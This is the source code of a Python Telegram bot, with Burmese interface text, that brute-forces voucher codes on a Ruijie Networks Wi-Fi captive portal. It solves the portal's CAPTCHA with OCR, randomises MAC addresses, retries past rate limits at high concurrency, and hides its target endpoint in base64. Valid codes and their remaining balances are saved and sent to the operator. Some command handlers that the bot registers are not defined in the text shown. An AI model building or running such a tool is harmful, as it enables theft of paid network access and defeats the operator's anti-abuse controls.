import asyncio, aiohttp, json, base64, random, re, os, string, time, uuid
import signal, sys
from telebot.async_telebot import AsyncTeleBot
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton
from aiohttp import web
from urllib.parse import urlparse, urljoin
import ipaddress
import cv2
import ddddocr
import numpy as np
from datetime import datetime, timezone
from typing import Dict, List, Optional, Any, Set
import logging
from dataclasses import dataclass, asdict
import aiosqlite

# ── Logging ───────────────────────────────────────────────────────────────
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)

# ── Configuration ───────────────────────────────────────────────────────────
@dataclass
class Config:
    BOT_TOKEN: str
    ADMIN_ID: str
    PORT: int = 8099
    CONCURRENCY: int = 300
    MAX_RESULTS_PER_CHAT: int = 1000
    DB_PATH: str = "voucher_bot.db"
    MAX_CODE_LENGTH: int = 20

    @classmethod
    def from_env(cls) -> "Config":
        token = os.environ.get("BOT_TOKEN", "")
        admin = os.environ.get("ADMIN_ID", "")
        if not token or not admin:
            raise ValueError("BOT_TOKEN and ADMIN_ID environment variables are required")
        return cls(
            BOT_TOKEN=token,
            ADMIN_ID=admin,
            PORT=int(os.environ.get("PORT", 8099)),
            CONCURRENCY=int(os.environ.get("CONCURRENCY", 300)),
            DB_PATH=os.environ.get("DB_PATH", "voucher_bot.db")
        )

# ── Database Layer (Async) ─────────────────────────────────────────────────
class Database:
    def __init__(self, db_path: str):
        self.db_path = db_path

    async def _init_db(self):
        async with aiosqlite.connect(self.db_path) as conn:
            await conn.executescript("""
                CREATE TABLE IF NOT EXISTS chat_sessions (
                    chat_id INTEGER PRIMARY KEY,
                    session_url TEXT NOT NULL,
                    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
                );

                CREATE TABLE IF NOT EXISTS success_codes (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    chat_id INTEGER NOT NULL,
                    code TEXT NOT NULL,
                    session_id TEXT,
                    plan TEXT DEFAULT 'N/A',
                    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                    UNIQUE(chat_id, code)
                );

                CREATE TABLE IF NOT EXISTS limited_codes (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    chat_id INTEGER NOT NULL,
                    code TEXT NOT NULL,
                    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                    UNIQUE(chat_id, code)
                );

                CREATE TABLE IF NOT EXISTS scan_params (
                    chat_id INTEGER PRIMARY KEY,
                    mode TEXT,
                    length INTEGER,
                    target INTEGER,
                    updated_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
                );

                CREATE TABLE IF NOT EXISTS settings (
                    chat_id INTEGER PRIMARY KEY,
                    notify_enabled INTEGER DEFAULT 1
                );

                CREATE INDEX IF NOT EXISTS idx_success_chat ON success_codes(chat_id);
                CREATE INDEX IF NOT EXISTS idx_limited_chat ON limited_codes(chat_id);
            """)
            await conn.commit()

    async def get_session(self, chat_id: int) -> Optional[str]:
        async with aiosqlite.connect(self.db_path) as conn:
            async with conn.execute(
                "SELECT session_url FROM chat_sessions WHERE chat_id = ?", (chat_id,)
            ) as cur:
                row = await cur.fetchone()
                return row[0] if row else None

    async def set_session(self, chat_id: int, url: str):
        async with aiosqlite.connect(self.db_path) as conn:
            await conn.execute(
                """INSERT INTO chat_sessions (chat_id, session_url) 
                   VALUES (?, ?) ON CONFLICT(chat_id) DO UPDATE SET session_url=excluded.session_url""",
                (chat_id, url)
            )
            await conn.commit()

    async def clear_session(self, chat_id: int):
        async with aiosqlite.connect(self.db_path) as conn:
            await conn.execute("DELETE FROM chat_sessions WHERE chat_id = ?", (chat_id,))
            await conn.commit()

    async def add_success(self, chat_id: int, code: str, session_id: str, plan: str) -> bool:
        try:
            async with aiosqlite.connect(self.db_path) as conn:
                await conn.execute(
                    """INSERT INTO success_codes (chat_id, code, session_id, plan) 
                       VALUES (?, ?, ?, ?)""",
                    (chat_id, code, session_id, plan)
                )
                # Keep only latest MAX_RESULTS
                await conn.execute(
                    """DELETE FROM success_codes WHERE id NOT IN (
                        SELECT id FROM success_codes WHERE chat_id = ? 
                        ORDER BY created_at DESC LIMIT ?
                    )""", (chat_id, Config.MAX_RESULTS_PER_CHAT)
                )
                await conn.commit()
                return True
        except aiosqlite.IntegrityError:
            return False

    async def add_limited(self, chat_id: int, code: str) -> bool:
        try:
            async with aiosqlite.connect(self.db_path) as conn:
                await conn.execute(
                    "INSERT INTO limited_codes (chat_id, code) VALUES (?, ?)",
                    (chat_id, code)
                )
                await conn.execute(
                    """DELETE FROM limited_codes WHERE id NOT IN (
                        SELECT id FROM limited_codes WHERE chat_id = ? 
                        ORDER BY created_at DESC LIMIT ?
                    )""", (chat_id, Config.MAX_RESULTS_PER_CHAT)
                )
                await conn.commit()
                return True
        except aiosqlite.IntegrityError:
            return False

    async def get_success(self, chat_id: int) -> List[Dict[str, str]]:
        async with aiosqlite.connect(self.db_path) as conn:
            conn.row_factory = aiosqlite.Row
            async with conn.execute(
                "SELECT code, session_id, plan FROM success_codes WHERE chat_id = ? ORDER BY created_at DESC",
                (chat_id,)
            ) as cur:
                rows = await cur.fetchall()
                return [dict(row) for row in rows]

    async def get_limited(self, chat_id: int) -> List[str]:
        async with aiosqlite.connect(self.db_path) as conn:
            async with conn.execute(
                "SELECT code FROM limited_codes WHERE chat_id = ? ORDER BY created_at DESC",
                (chat_id,)
            ) as cur:
                rows = await cur.fetchall()
                return [row[0] for row in rows]

    async def clear_results(self, chat_id: int):
        async with aiosqlite.connect(self.db_path) as conn:
            await conn.execute("DELETE FROM success_codes WHERE chat_id = ?", (chat_id,))
            await conn.execute("DELETE FROM limited_codes WHERE chat_id = ?", (chat_id,))
            await conn.commit()

    async def clear_limited_only(self, chat_id: int):
        async with aiosqlite.connect(self.db_path) as conn:
            await conn.execute("DELETE FROM limited_codes WHERE chat_id = ?", (chat_id,))
            await conn.commit()

    async def save_scan_params(self, chat_id: int, mode: str, length: int, target: Optional[int]):
        async with aiosqlite.connect(self.db_path) as conn:
            await conn.execute(
                """INSERT INTO scan_params (chat_id, mode, length, target) 
                   VALUES (?, ?, ?, ?) ON CONFLICT(chat_id) DO UPDATE 
                   SET mode=excluded.mode, length=excluded.length, target=excluded.target""",
                (chat_id, mode, length, target)
            )
            await conn.commit()

    async def get_scan_params(self, chat_id: int) -> Optional[Dict[str, Any]]:
        async with aiosqlite.connect(self.db_path) as conn:
            async with conn.execute(
                "SELECT mode, length, target FROM scan_params WHERE chat_id = ?", (chat_id,)
            ) as cur:
                row = await cur.fetchone()
                if row:
                    return {"mode": row[0], "length": row[1], "target": row[2]}
                return None

    async def clear_scan_params(self, chat_id: int):
        async with aiosqlite.connect(self.db_path) as conn:
            await conn.execute("DELETE FROM scan_params WHERE chat_id = ?", (chat_id,))
            await conn.commit()

    async def get_notify(self, chat_id: int) -> bool:
        async with aiosqlite.connect(self.db_path) as conn:
            async with conn.execute(
                "SELECT notify_enabled FROM settings WHERE chat_id = ?", (chat_id,)
            ) as cur:
                row = await cur.fetchone()
                return bool(row[0]) if row else True

    async def set_notify(self, chat_id: int, enabled: bool):
        async with aiosqlite.connect(self.db_path) as conn:
            await conn.execute(
                """INSERT INTO settings (chat_id, notify_enabled) VALUES (?, ?)
                   ON CONFLICT(chat_id) DO UPDATE SET notify_enabled=excluded.notify_enabled""",
                (chat_id, int(enabled))
            )
            await conn.commit()

# ── Domain Models ───────────────────────────────────────────────────────────
@dataclass
class ScanTask:
    task: asyncio.Task
    stop: bool
    scan_id: str

BRUTE_MODES = {
    "1": {"name": "ဂဏန်းသီးသန့် (0-9)", "charset": string.digits},
    "2": {"name": "အင်္ဂလိပ်စာလုံးအသေး (a-z)", "charset": string.ascii_lowercase},
    "3": {"name": "အင်္ဂလိပ်စာလုံးအကြီး (A-Z)", "charset": string.ascii_uppercase},
    "4": {"name": "စာလုံးအကြီး+အသေး (a-zA-Z)", "charset": string.ascii_letters},
    "5": {"name": "စာလုံး+ဂဏန်း (a-z, 0-9)", "charset": string.ascii_lowercase + string.digits},
}

# ── CAPTCHA Handler ─────────────────────────────────────────────────────────
class CaptchaSolver:
    def __init__(self):
        self._ocr = ddddocr.DdddOcr(show_ad=False)

    def _preprocess(self, image_bytes: bytes) -> Optional[bytes]:
        nparr = np.frombuffer(image_bytes, np.uint8)
        img = cv2.imdecode(nparr, cv2.IMREAD_COLOR)
        if img is None:
            return None
        gray = cv2.cvtColor(img, cv2.COLOR_BGR2GRAY)
        blur = cv2.GaussianBlur(gray, (3, 3), 0)
        _, thresh = cv2.threshold(blur, 0, 255, cv2.THRESH_BINARY + cv2.THRESH_OTSU)
        _, buf = cv2.imencode('.png', thresh)
        return buf.tobytes()

    async def solve(self, image_bytes: bytes) -> Optional[str]:
        def _sync():
            processed = self._preprocess(image_bytes)
            if not processed:
                return None
            return self._ocr.classification(processed).upper()
        return await asyncio.to_thread(_sync)

# ── Session Manager ─────────────────────────────────────────────────────────
class SessionManager:
    def __init__(self):
        self._connector: Optional[aiohttp.TCPConnector] = None
        self._session: Optional[aiohttp.ClientSession] = None

    async def initialize(self):
        self._connector = aiohttp.TCPConnector(limit=1000, ttl_dns_cache=300)
        self._session = aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=30),
            connector=self._connector,
            connector_owner=False
        )

    async def close(self):
        if self._session and not self._session.closed:
            await self._session.close()
        if self._connector:
            await self._connector.close()

    @property
    def session(self) -> aiohttp.ClientSession:
        if not self._session:
            raise RuntimeError("Session not initialized")
        return self._session

    @property
    def connector(self) -> aiohttp.TCPConnector:
        if not self._connector:
            raise RuntimeError("Connector not initialized")
        return self._connector

# ── Voucher Checker ──────────────────────────────────────────────────────────
class VoucherChecker:
    POST_URL = base64.b64decode(
        b'aHR0cHM6Ly9wb3J0YWwtYXMucnVpamllbmV0d29ya3MuY29tL2FwaS9hdXRoL3ZvdWNoZXIvP2xhbmc9ZW5fVVM='
    ).decode()

    def __init__(self, session_mgr: SessionManager, db: Database, solver: CaptchaSolver):
        self.session_mgr = session_mgr
        self.db = db
        self.solver = solver

    @staticmethod
    def get_mac() -> str:
        first = random.choice([0x02, 0x06, 0x0A, 0x0E])
        mac = [first] + [random.randint(0x00, 0xff) for _ in range(5)]
        return ':'.join(f'{x:02x}' for x in mac)

    @staticmethod
    def replace_mac(url: str, new_mac: str) -> str:
        if 'mac=' not in url:
            # If no mac param, append it
            sep = '&' if '?' in url else '?'
            return f"{url}{sep}mac={new_mac}"
        return re.sub(r'(?<=mac=)[^&]+', new_mac, url)

    async def get_session_id(self, session_url: str, prev: Optional[str] = None) -> Optional[str]:
        url = self.replace_mac(session_url, self.get_mac())
        headers = {
            'accept': 'text/html,application/xhtml+xml,*/*;q=0.8',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        }
        try:
            async with self.session_mgr.session.get(
                url, headers=headers, allow_redirects=True,
                timeout=aiohttp.ClientTimeout(total=15)
            ) as req:
                sid = re.search(r"[?&]sessionId=([a-zA-Z0-9]+)", str(req.url))
                return sid.group(1) if sid else prev
        except Exception as e:
            logger.debug(f"get_session_id: {e}")
            return prev

    async def get_captcha_image(self, session_id: str) -> bytes:
        headers = {
            'authority': 'portal-as.ruijienetworks.com',
            'accept': 'image/*,*/*;q=0.8',
            'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
        }
        params = {'sessionId': session_id, '_t': str(time.time())}
        async with self.session_mgr.session.get(
            'https://portal-as.ruijienetworks.com/api/auth/captcha/image',
            params=params, headers=headers, timeout=aiohttp.ClientTimeout(total=10)
        ) as req:
            return await req.read()

    async def verify_captcha(self, session_id: str, text: str) -> bool:
        headers = {
            'authority': 'portal-as.ruijienetworks.com',
            'content-type': 'application/json',
            'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
        }
        async with self.session_mgr.session.post(
            'https://portal-as.ruijienetworks.com/api/auth/captcha/verify',
            headers=headers, json={'sessionId': session_id, 'authCode': text},
            timeout=aiohttp.ClientTimeout(total=10)
        ) as req:
            data = await req.json(content_type=None)
            return data.get("success") is True

    async def get_balance(self, token: str) -> str:
        urls = [
            f"https://portal-as.ruijienetworks.com/api/auth/balance/getBalance/{token}",
            f"https://portal-as.ruijienetworks.com/api/macc2/balance/getBalance/{token}",
        ]
        headers = {
            'accept': 'application/json, text/javascript, */*; q=0.01',
            'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
            'x-requested-with': 'XMLHttpRequest',
        }

        def _parse_seconds(val: int) -> str:
            secs = int(val)
            hours = secs // 3600
            mins = (secs % 3600) // 60
            return f"{hours}h {mins}m" if hours > 0 else (f"{mins}m" if mins > 0 else f"{secs}s")

        def _parse_minutes(val: int) -> str:
            total = int(val)
            if total <= 0: return "0m"
            if total < 60: return f"{total}m"
            h = total // 60; m = total % 60
            if h < 24: return f"{h}h {m}m" if m else f"{h}h"
            d = h // 24; rh = h % 24
            if d < 30: return f"{d}d {rh}h" if rh else f"{d}d"
            mo = d // 30; rd = d % 30
            return f"{mo}mo {rd}d" if rd else f"{mo}mo"

        for url in urls:
            try:
                async with self.session_mgr.session.get(
                    url, headers=headers, timeout=aiohttp.ClientTimeout(total=10)
                ) as resp:
                    if resp.status != 200:
                        continue
                    data = await resp.json(content_type=None)
                    candidates = [data]
                    for k in ['result', 'data']:
                        if isinstance(data, dict) and isinstance(data.get(k), dict):
                            candidates.append(data[k])
                    for d in candidates:
                        if not isinstance(d, dict):
                            continue
                        for key in ['totalMinutes', 'remainingMinutes', 'remainMinutes', 
                                   'leftMinutes', 'balance', 'remaining']:
                            if d.get(key) is not None:
                                return _parse_minutes(d[key])
                        for key in ['remainingSeconds', 'remainTime', 'remainingTime', 
                                   'leftTime', 'timeLeft']:
                            if d.get(key) is not None:
                                return _parse_seconds(d[key])
            except Exception as e:
                logger.debug(f"get_balance {url}: {e}")
        return "N/A"

    async def check_code(self, session_url: str, code: str, chat_id: int, 
                        scan_id: Optional[str] = None, recheck: bool = False) -> Optional[Dict[str, Any]]:
        response = None
        session_id = None

        for attempt in range(3):
            async with aiohttp.ClientSession(
                connector=self.session_mgr.connector,
                connector_owner=False,
                cookie_jar=aiohttp.CookieJar(),
                timeout=aiohttp.ClientTimeout(total=30)
            ) as ts:
                session_id = await self.get_session_id(session_url)
                if not session_id:
                    continue

                auth_code = None
                for _ in range(8):
                    try:
                        img = await self.get_captcha_image(session_id)
                        text = await self.solver.solve(img)
                        if text and await self.verify_captcha(session_id, text):
                            auth_code = text
                            break
                    except Exception:
                        continue
                if not auth_code:
                    continue

                data = {
                    "accessCode": code, 
                    "sessionId": session_id,
                    "apiVersion": 1, 
                    "authCode": auth_code
                }
                headers = {
                    "authority": "portal-as.ruijienetworks.com",
                    "accept": "*/*",
                    "accept-language": "en-US,en;q=0.9",
                    "content-type": "application/json",
                    "origin": "https://portal-as.ruijienetworks.com",
                    "referer": f"https://portal-as.ruijienetworks.com/download/static/maccauth/src/index.html?sessionId={session_id}",
                    "user-agent": "Mozilla/5.0 (Linux; Android 12; K) AppleWebKit/537.36",
                }
                try:
                    async with ts.post(self.POST_URL, json=data, headers=headers) as req:
                        response = await req.text()
                        logger.debug(f"[voucher] code={code} attempt={attempt+1} status={req.status}")
                except Exception as e:
                    logger.debug(f"perform_check post: {e}")
                    return None

            if response and 'request limited' in response:
                logger.warning(f"Rate limited on code={code}, retrying ({attempt+1}/3)")
                await asyncio.sleep(2)
                continue
            break

        if not response:
            return None

        if 'logonUrl' in response:
            plan_str = "N/A"
            try:
                res_data = json.loads(response)
                logon_url = res_data.get("result", {}).get("logonUrl", "") if isinstance(res_data, dict) else ""
                # FIXED: Better regex for token extraction
                tm = re.search(r'token=([^&]+)', logon_url)
                token = tm.group(1) if tm else session_id
                fetched = await self.get_balance(token)
                if fetched not in ("N/A", "Error"):
                    plan_str = fetched
            except Exception:
                pass

            if not recheck:
                await self.db.add_success(chat_id, code, session_id or "", plan_str)
            return {"code": code, "session_id": session_id or "", "plan": plan_str}

        elif 'STA' in response:
            if not recheck:
                await self.db.add_limited(chat_id, code)
            return None

        return None

# ── SSRF Guard ──────────────────────────────────────────────────────────────
def is_safe_url(url: str) -> bool:
    try:
        parsed = urlparse(url)
        if parsed.scheme not in ("http", "https"):
            return False
        host = parsed.hostname or ""
        if not host:
            return False
        if host.lower() in ("localhost", "0.0.0.0"):
            return False
        try:
            addr = ipaddress.ip_address(host)
            if any([addr.is_loopback, addr.is_private, addr.is_link_local,
                    addr.is_reserved, addr.is_unspecified, addr.is_multicast]):
                return False
        except ValueError:
            pass
        return True
    except Exception:
        return False

# ── Bot Application ─────────────────────────────────────────────────────────
class VoucherBot:
    def __init__(self, config: Config):
        self.config = config
        self.bot = AsyncTeleBot(config.BOT_TOKEN)
        self.db = Database(config.DB_PATH)
        self.session_mgr = SessionManager()
        self.captcha_solver = CaptchaSolver()
        self.checker = VoucherChecker(self.session_mgr, self.db, self.captcha_solver)

        self.scan_tasks: Dict[int, ScanTask] = {}
        self.pending_brute: Dict[int, Dict[str, Any]] = {}
        self.success_messages: Dict[int, int] = {}
        self.limited_messages: Dict[int, int] = {}
        self._semaphores: Dict[int, asyncio.Semaphore] = {}
        self._start_time = time.monotonic()
        self._shutdown_event = asyncio.Event()

        # Scan progress tracking for /status
        self.scan_progress: Dict[int, Dict[str, Any]] = {}

        # Deduplication: track checked codes per chat (memory only, limited size)
        self.checked_codes: Dict[int, Set[str]] = {}

        self._register_handlers()

    def _register_handlers(self):
        self.bot.message_handler(commands=['start'])(self.cmd_start)
        self.bot.message_handler(commands=['help'])(self.cmd_help)
        self.bot.message_handler(commands=['id'])(self.cmd_id)
        self.bot.message_handler(commands=['setup'])(self.cmd_setup)
        self.bot.message_handler(commands=['brute'])(self.cmd_brute)
        self.bot.callback_query_handler(func=lambda call: call.data in ["resume_scan", "new_scan"])(self.handle_resume_callback)
        self.bot.message_handler(commands=['stop'])(self.cmd_stop)
        self.bot.message_handler(commands=['resume'])(self.cmd_resume)
        self.bot.message_handler(commands=['status'])(self.cmd_status)
        self.bot.message_handler(commands=['saved'])(self.cmd_saved)
        self.bot.message_handler(commands=['delete_saved'])(self.cmd_delete_saved)
        self.bot.message_handler(commands=['clear_limited'])(self.cmd_clear_limited)
        self.bot.message_handler(commands=['notify'])(self.cmd_notify)
        self.bot.message_handler(commands=['recheck'])(self.cmd_recheck)
        self.bot.message_handler(commands=['export'])(self.cmd_export)

    def is_admin(self, chat_id: int) -> bool:
        return str(chat_id) == str(self.config.ADMIN_ID)

    def _get_sem(self, chat_id: int) -> asyncio.Semaphore:
        if chat_id not in self._semaphores:
            self._semaphores[chat_id] = asyncio.Semaphore(self.config.CONCURRENCY)
        return self._semaphores[chat_id]

    @staticmethod
    def format_progress(checked: int, speed: float = 0, found: int = 0, 
                       target: Optional[int] = None, mode: Optional[str] = None, 
                       length: Optional[int] = None) -> str:
        mode_name = BRUTE_MODES.get(str(mode), {}).get("name", "") if mode else ""
        lines = ["📋 Status: Running"]
        if mode_name:
            lines.append(f"🎯 Mode: {mode_name}")
        if length:
            lines.append(f"📏 Length: {length}")
        lines += [
            f"⚡ Speed: {speed:,.0f}/min",
            f"🔍 Checked: {checked:,}",
            f"💎 Found: {found}",
        ]
        if target:
            lines.append(f"🏆 Target: {found}/{target}")
        return "\n".join(lines)

    async def _update_success_msg(self, chat_id: int):
        if not await self.db.get_notify(chat_id):
            return
        success = await self.db.get_success(chat_id)
        if not success:
            return
        code_line = "\n".join([f"`{i['code']}` – {i.get('plan', 'N/A')}" for i in success])
        text = f"✅ Success Codes:\n{code_line}"
        try:
            if chat_id not in self.success_messages:
                sent = await self.bot.send_message(chat_id, text, parse_mode="Markdown")
                self.success_messages[chat_id] = sent.message_id
            else:
                await self.bot.edit_message_text(
                    chat_id=chat_id, message_id=self.success_messages[chat_id],
                    text=text, parse_mode="Markdown"
                )
        except Exception:
            # FIXED: If edit fails (message deleted), recreate
            self.success_messages.pop(chat_id, None)
            try:
                sent = await self.bot.send_message(chat_id, text, parse_mode="Markdown")
                self.success_messages[chat_id] = sent.message_id
            except Exception:
                pass

    async def _update_limited_msg(self, chat_id: int):
        if not await self.db.get_notify(chat_id):
            return
        limited = await self.db.get_limited(chat_id)
        if not limited:
            return
        limited_line = "\n".join(limited)
        text = f"⚠️ Limited Codes:\n{limited_line}"
        try:
            if chat_id not in self.limited_messages:
                sent = await self.bot.send_message(chat_id, text)
                self.limited_messages[chat_id] = sent.message_id
            else:
                await self.bot.edit_message_text(
                    chat_id=chat_id, message_id=self.limited_messages[chat_id], text=text
                )
        except Exception:
            # FIXED: If edit fails (message deleted), recreate
            self.limited_messages.pop(chat_id, None)
            try:
                sent = await self.bot.send_message(chat_id, text)
                self.limited_messages[chat_id] = sent.message_id
            except Exception:
                pass

    async def run_bruteforce(self, mode: str, length: int, chat_id: int, 
                            session_url: str, scan_id: str,
                            target: Optional[int] = None, 
                            progress_msg: Optional[Any] = None):
        sem = self._get_sem(chat_id)
        checked = 0
        found = 0
        scan_start = time.monotonic()
        charset = BRUTE_MODES[str(mode)]["charset"]

        # Initialize deduplication set for this chat
        if chat_id not in self.checked_codes:
            self.checked_codes[chat_id] = set()
        checked_set = self.checked_codes[chat_id]

        # Limit dedup set size to prevent memory bloat
        MAX_DEDUP_SIZE = 500000

        def iter_codes():
            while True:
                code = "".join(random.choice(charset) for _ in range(length))
                if code not in checked_set:
                    yield code

        code_iter = iter_codes()
        progress_id = progress_msg.message_id if progress_msg else None

        try:
            while not self._shutdown_event.is_set():
                task = self.scan_tasks.get(chat_id)
                if not task or task.scan_id != scan_id:
                    return
                if task.stop:
                    await self.db.save_scan_params(chat_id, mode, length, target)
                    self.scan_tasks.pop(chat_id, None)
                    return

                batch = []
                for _ in range(500):
                    code = next(code_iter)
                    batch.append(code)
                    checked_set.add(code)

                # Trim dedup set if too large
                if len(checked_set) > MAX_DEDUP_SIZE:
                    # Keep only most recent half
                    checked_set.clear()

                async def _check(code: str) -> Optional[Dict[str, Any]]:
                    async with sem:
                        return await self.checker.check_code(session_url, code, chat_id, scan_id)

                results = await asyncio.gather(*[_check(c) for c in batch], return_exceptions=True)

                for res in results:
                    if res and isinstance(res, dict):
                        found += 1
                        await self._update_success_msg(chat_id)
                        if target and found >= target:
                            if progress_id:
                                try:
                                    await self.bot.edit_message_text(
                                        chat_id=chat_id, message_id=progress_id,
                                        text=f"🎯 Target {target} ရောက်ပါပြီ! ရှာဖွေမှုရပ်သည်။"
                                    )
                                except Exception:
                                    pass
                            self.scan_tasks.pop(chat_id, None)
                            await self.db.clear_scan_params(chat_id)
                            return

                checked += len(batch)
                elapsed = time.monotonic() - scan_start
                speed = (checked / elapsed * 60) if elapsed > 0 else 0
                text = self.format_progress(checked, speed, found, target, mode, length)

                # Update progress tracking for /status
                self.scan_progress[chat_id] = {
                    "checked": checked,
                    "speed": speed,
                    "found": found,
                    "target": target,
                    "mode": mode,
                    "length": length,
                    "start_time": scan_start
                }

                if progress_id:
                    try:
                        await self.bot.edit_message_text(
                            chat_id=chat_id, message_id=progress_id, text=text
                        )
                    except Exception:
                        try:
                            nm = await self.bot.send_message(chat_id, text)
                            progress_id = nm.message_id
                        except Exception:
                            pass

        except asyncio.CancelledError:
            await self.db.save_scan_params(chat_id, mode, length, target)
        finally:
            self.scan_tasks.pop(chat_id, None)
            self.scan_progress.pop(chat_id, None)

    # ── Commands ───────────────────────────────────────────────────────────
    async def cmd_start(self, message):
        await self.bot.reply_to(message,
            "🤖 Voucher Bot မှ ကြိုဆိုပါသည်!\n/help ဖြင့် အသုံးပြုနည်းကြည့်ပါ။"
        )

    async def cmd_help(self, message):
        await self.bot.reply_to(message,
            "📖 Voucher Bot အသုံးပြုနည်း လမ်းညွှန်\n\n"
            "၁။ Setup:\n   /setup <url>\n\n"
            "၂။ ရှာဖွေခြင်း:\n   /brute <mode> <length> [target]\n"
            "   Mode:\n     1 = ဂဏန်းသီးသန့် (0-9)\n     2 = အင်္ဂလိပ်စာလုံးအသေး (a-z)\n"
            "     3 = အင်္ဂလိပ်စာလုံးအကြီး (A-Z)\n     4 = စာလုံးအကြီး+အသေး (a-zA-Z)\n"
            "     5 = စာလုံး+ဂဏန်း (a-z, 0-9)\n   ဥပမာ: /brute 1 6 5\n\n"
            "၃။ /status  – အခြေအနေကြည့်\n၄။ /stop    – ရပ်တန့်ခြင်း\n"
            "၅။ /resume  – ဆက်ရှာဖွေခြင်း\n၆။ /saved   – ရလဒ်ကြည့်ခြင်း\n"
            "၇။ /delete_saved – ရလဒ်ဖျက်ခြင်း\n၈။ /clear_limited – Limited codes သပ်သပ်ဖျက်ခြင်း\n"
            "၉။ /recheck – Success codes ပြန်စစ်ခြင်း\n"
            "၁၀။ /export – Codes file အနေနဲ့ download\n"
            "၁၁။ /notify  – Notification ON/OFF\n"
            "၁၂။ /id – သင့် Chat ID ကြည့်ခြင်း"
        )

    async def cmd_id(self, message):
        await self.bot.reply_to(message, f"🆔 သင့် Chat ID: `{message.chat.id}`")

    async def cmd_setup(self, message):
        if not self.is_admin(message.chat.id):
            await self.bot.reply_to(message, "❌ No Permission")
            return
        args = message.text.split(maxsplit=1)
        if len(args) < 2:
            await self.bot.reply_to(message, "အသုံးပြုနည်း:\n/setup <session_url>")
            return

        url = args[1].strip()
        chat_id = message.chat.id

        await self.bot.reply_to(message, "⏳ Session URL စစ်ဆေးနေပါသည်...")

        if not is_safe_url(url):
            await self.bot.reply_to(message, "❌ Session URL မှားယွင်းနေပါသည် (သို့) sessionId မတွေ့ပါ။")
            return

        try:
            headers = {
                'accept': 'text/html,*/*;q=0.8',
                'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
            }
            async with self.session_mgr.session.get(
                url, allow_redirects=False, headers=headers,
                timeout=aiohttp.ClientTimeout(total=15)
            ) as first:
                location = first.headers.get("Location", "")
                valid = False
                if location:
                    # FIXED: Handle relative redirects with urljoin
                    full_location = urljoin(str(first.url), location)
                    if is_safe_url(full_location):
                        async with self.session_mgr.session.get(
                            full_location, allow_redirects=False, headers=headers,
                            timeout=aiohttp.ClientTimeout(total=15)
                        ) as resp:
                            valid = "sessionId" in str(resp.url) or "sessionId" in full_location
                else:
                    valid = "sessionId" in str(first.url) or "sessionId" in location

                if valid:
                    await self.db.set_session(chat_id, url)
                    await self.db.clear_results(chat_id)
                    await self.db.clear_scan_params(chat_id)
                    self.pending_brute.pop(chat_id, None)
                    self.success_messages.pop(chat_id, None)
                    self.limited_messages.pop(chat_id, None)
                    self.checked_codes.pop(chat_id, None)
                    await self.bot.reply_to(message, 
                        "✅ Session URL သိမ်းဆည်းပြီးပါပြီ!\n/brute ဖြင့် စတင်နိုင်ပါပြီ။")
                else:
                    await self.bot.reply_to(message, 
                        "❌ Session URL မှားယွင်းနေပါသည် (သို့) sessionId မတွေ့ပါ။")
        except Exception as e:
            logger.error(f"check_session_url: {e}")
            await self.bot.reply_to(message, "❌ Session URL စစ်ဆေးရာတွင် အမှားရှိပါသည်။")

    async def cmd_brute(self, message):
        if not self.is_admin(message.chat.id):
            await self.bot.reply_to(message, "❌ No Permission")
            return

        args = message.text.split()
        if len(args) < 3:
            await self.bot.reply_to(message,
                "အသုံးပြုနည်း:\n/brute <mode> <length> [target]\n\nဥပမာ:\n/brute 1 6\n/brute 1 6 5")
            return

        mode_str = args[1]
        if mode_str not in BRUTE_MODES:
            await self.bot.reply_to(message, "❌ Mode မမှန်ပါ။ 1-5 အကြား ရွေးပါ။")
            return

        try:
            length = int(args[2])
            if not 1 <= length <= self.config.MAX_CODE_LENGTH:
                raise ValueError
        except ValueError:
            await self.bot.reply_to(message, f"❌ Length သည် 1-{self.config.MAX_CODE_LENGTH} ကြား ဂဏန်းဖြစ်ရပါမည်။")
            return

        target = None
        if len(args) >= 4:
            try:
                target = int(args[3])
            except ValueError:
                await self.bot.reply_to(message, "❌ Target သည် ဂဏန်းဖြစ်ရပါမည်။")
                return

        chat_id = message.chat.id
        session_url = await self.db.get_session(chat_id)
        if not session_url:
            await self.bot.reply_to(message, "❌ /setup ဖြင့် Session URL ထည့်ပါ။")
            return

        if chat_id in self.scan_tasks and not self.scan_tasks[chat_id].task.done():
            await self.bot.reply_to(message, "⚠️ ရှာဖွေမှု မပြီးသေးပါ။ /stop ဦးသုံးပါ။")
            return

        prev_params = await self.db.get_scan_params(chat_id)
        if prev_params:
            markup = InlineKeyboardMarkup()
            markup.add(
                InlineKeyboardButton("▶️ Resume", callback_data="resume_scan"),
                InlineKeyboardButton("🆕 New Scan", callback_data="new_scan")
            )
            self.pending_brute[chat_id] = {"mode": mode_str, "length": length, "target": target}
            await self.bot.reply_to(message,
                f"ယခင် scan ရပ်ထားသည် (mode:{prev_params['mode']} length:{prev_params['length']}).\n"
                f"ပြန်စမလား, အသစ်စမလား?",
                reply_markup=markup)
            return

        await self._start_brute_scan(chat_id, mode_str, length, target, message)

    async def _start_brute_scan(self, chat_id: int, mode: str, length: int, 
                                target: Optional[int], original_message):
        mode_name = BRUTE_MODES[str(mode)]["name"]
        target_note = f" | Target: {target}" if target else ""
        progress_msg = await self.bot.send_message(
            chat_id,
            f"🔍 ရှာဖွေမှု စတင်သည်\n🎯 Mode: {mode_name}\n📏 Length: {length}{target_note}"
        )
        scan_id = str(uuid.uuid4())
        task = asyncio.create_task(
            self.run_bruteforce(mode, length, chat_id,
                              await self.db.get_session(chat_id),
                              scan_id, target, progress_msg)
        )
        self.scan_tasks[chat_id] = ScanTask(task=task, stop=False, scan_id=scan_id)
        self.success_messages.pop(chat_id, None)
